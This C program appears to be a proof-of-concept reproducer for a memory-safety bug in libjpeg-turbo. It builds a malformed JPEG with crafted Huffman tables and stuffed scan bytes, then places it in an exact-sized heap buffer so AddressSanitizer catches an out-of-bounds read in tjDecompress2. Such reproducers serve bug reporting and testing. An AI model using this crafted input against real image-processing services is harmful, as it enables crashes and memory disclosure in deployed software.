#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include "turbojpeg.h"

static size_t append_seg(unsigned char *out, unsigned char marker,
                         const unsigned char *payload, size_t plen) {
    size_t seglen = plen + 2;
    out[0] = 0xFF;
    out[1] = marker;
    out[2] = (unsigned char)((seglen >> 8) & 0xFF);
    out[3] = (unsigned char)(seglen & 0xFF);
    memcpy(out + 4, payload, plen);
    return 4 + plen;
}

int main(void) {
    unsigned char buf[2048];
    size_t pos = 0;
    buf[pos++] = 0xFF;
    buf[pos++] = 0xD8;

    unsigned char dqt[65];
    dqt[0] = 0;
    memset(dqt + 1, 1, 64);
    pos += append_seg(buf + pos, 0xDB, dqt, sizeof(dqt));

    unsigned char sof0[11] = { 8, 0, 8, 0, 16, 1, 1, 0x11, 0 };
    pos += append_seg(buf + pos, 0xC0, sof0, 9);

    unsigned char dht[1 + 16 + 256];
    memset(dht, 0, sizeof(dht));
    dht[1 + 8] = 255;
    dht[1 + 9] = 1;
    dht[0] = 0x00;
    dht[1 + 16 + 255] = 15;
    pos += append_seg(buf + pos, 0xC4, dht, sizeof(dht));

    dht[0] = 0x10;
    dht[1 + 16 + 255] = 0x0F;
    pos += append_seg(buf + pos, 0xC4, dht, sizeof(dht));

    unsigned char sos[6] = { 1, 1, 0x00, 0, 63, 0 };
    pos += append_seg(buf + pos, 0xDA, sos, sizeof(sos));

    for (int i = 0; i < 256; i++) {
        buf[pos++] = 0xFF;
        buf[pos++] = 0x00;
    }

    /* Allocate exact-sized heap buffer so ASan redzone sits immediately at offset pos */
    unsigned char *exact = malloc(pos);
    if (!exact) return 1;
    memcpy(exact, buf, pos);

    tjhandle h = tjInitDecompress();
    unsigned char dst[16 * 8 * 3];
    int rc = tjDecompress2(h, exact, (unsigned long)pos, dst, 16, 0, 8, TJPF_RGB, 0);
    printf("tjDecompress2 rc=%d err=%s\n", rc, rc < 0 ? tjGetErrorStr2(h) : "NONE");
    tjDestroy(h);
    free(exact);
    return 0;
}
